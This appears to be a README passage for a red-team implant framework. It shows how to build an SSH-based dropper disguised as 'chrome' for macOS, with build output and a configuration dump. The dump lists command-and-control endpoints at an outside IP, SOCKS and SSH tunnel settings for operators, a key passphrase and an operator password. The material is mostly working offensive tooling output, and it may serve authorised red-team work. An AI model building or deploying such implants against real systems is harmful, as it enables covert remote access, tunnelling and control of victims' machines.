### Build Dropper and Create Keys

The implant can be build as either an executable or a shared library which can be loaded in a cradle (or LD_PRELOADED with something like [Zombieant](https://github.com/dsnezhkov/zombieant)) 

The process of implant generation keys off of the `ImplantID` parameter in the `build.config` file. A lot of things  like user names, folder structure and reporting works with the id. 

An RTO may build the implant this way, and the build out put will look like the following:

`$ ./tools/build.sh ./conf/build.profile `

```
        Cutting Implant ID 4fa48c653682c3b04add14f434a3114 for target (darwin/amd64)

### PHASE I:  Implant Generation ###
------------------------------------

[*] Building Keys For 4fa48c653682c3b04add14f434a3114 
[+] Generating PK
2019/04/05 00:32:51 Private Key generated
[+] Generating PUB from PK (SSH pub)
2019/04/05 00:32:51 Public key generated
[+] Encoding PK to PEM
[+] Writing PK to file: ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.pk 
2019/04/05 00:32:51 Key saved to: ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.pk
[+] Writing PUB to file: ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.pub 
2019/04/05 00:32:51 Key saved to: ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.pub
[+] Encrypting PK with passphrase (transmission/storage)
[+] Encoding PK B64 armored PK (transmission)
[+] Saving B64 armored PK to file: ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.bpk
2019/04/05 00:32:51 Key saved to: ./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.bpk


[*] Building dropper 4fa48c653682c3b04add14f434a3114 (chrome) for darwin / amd64 


**********************************************

Implant: chrome (6942380 bytes) Generated
!!! Here is the info on Implant configuraton !!!
!!! Record the info somewhere safe and we have saved a copy here !!!
!!!     Implant Info: /Users/dimas/Code/go/src/sshpipe/out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.info               !!!
!!! This info is mostly embedded in the Implant.                 !!!
!!! Again, save it, or you will need to regenerate the implant.  !!!
**********************************************
```
The build process creates `ImplantID` specific key material and saves important information on agent properties and context into the file `<ImplantID>.build` which RTOs can use as a reference during the deployment and operation lifecycle of the implant. RTO can refer to the annotated sample `build.conf` implant profile for what these configuration stanzas mean. 

```
-------------- START INFO--------------

(Blue) Implant Egress HTTP Proxy Info
    +HTTP Proxy:(from env?) yes
     HTTP Proxy: http://167.99.88.24:8080
     HTTP Proxy AuthUser companyuser
     HTTP Proxy AuthPass <masked>

(Blue) Implant Execution Context
    Daemonize? no
    PIDFile: /tmp/chrome.pid
    LogFile (!! Debug locally !!): /tmp/chrome.log
    SSHEnvTerm xterm
    SSHShell /bin/sh

(Yellow/Red) Implant HTTP/WS/WSS Wrap Endpoints
    HTTP Endpoint: http://167.99.88.24:8082
    WS Endpoint: wss://167.99.88.24:8082/stream

(Yellow/Red) SSH Rendezvous Point:
    SSHServerHost=127.0.0.1
    SSHServerPort=222
    SSHServerUser=4fa48c653682c3b04add14f434a3114

(Yellow/Red) SSH Key Hosting / Embedding:
    +SSHServerUserKeyFile=./out/4fa48c653682c3b04add14f434a3114/4fa48c653682c3b04add14f434a3114.bpk
    SSHServerUserKeyUrl=http://127.0.0.1:9000/4fa48c653682c3b04add14f434a3114.bpk
    SSHServerUserKeyPassphrase=7acf0d4ea272b24e095d5d74940a658

(Red) RT Operator Interface to SSH Implant Channel:
    SSHRemoteCmdHost=127.0.0.1
    SSHRemoteCmdPort=2022

(Red) RT Operator SSH Tunnel Usage and Authentication Info
    SSHRemoteCmdUser=operator
    SSHRemoteCmdPwd=f525a463a8a7fb3a5a11715bec926dd

(Red) RT Operator SOCKS Tunnel Usage Info:
    SSHRemoteSocksHost=127.0.0.1
    SSHRemoteSocksPort=1080
-------------- END INFO----------------
```

Some key material is embedded in ecrypted format into the implant itself so that the implant is self-aware when it needs to communciate with the receiving severs. The build script also packages the key material used for infrastructure deployment putposes: 

```
[*] Packaging 4fa48c653682c3b04add14f434a3114 for infrastructure deployment 
~/Code/go/src/sshpipe/out/4fa48c653682c3b04add14f434a3114 ~/Code/go/src/sshpipe
a ./4fa48c653682c3b04add14f434a3114.pk
a ./4fa48c653682c3b04add14f434a3114.bpk
a ./4fa48c653682c3b04add14f434a3114.pub
~/Code/go/src/sshpipe

```
Followed that the build script creates an _EXPLAIN PLAN_ for what a likely deployment would be based on the paramters provided in the `build.config` and what RTOs can expect during *detonation* and *operation* phases of the implant lifecycle. 
 
 [![asciicast](https://asciinema.org/a/KWa6lgmR2mCrZc3vWJQ1ij0up.svg)](https://asciinema.org/a/KWa6lgmR2mCrZc3vWJQ1ij0up)

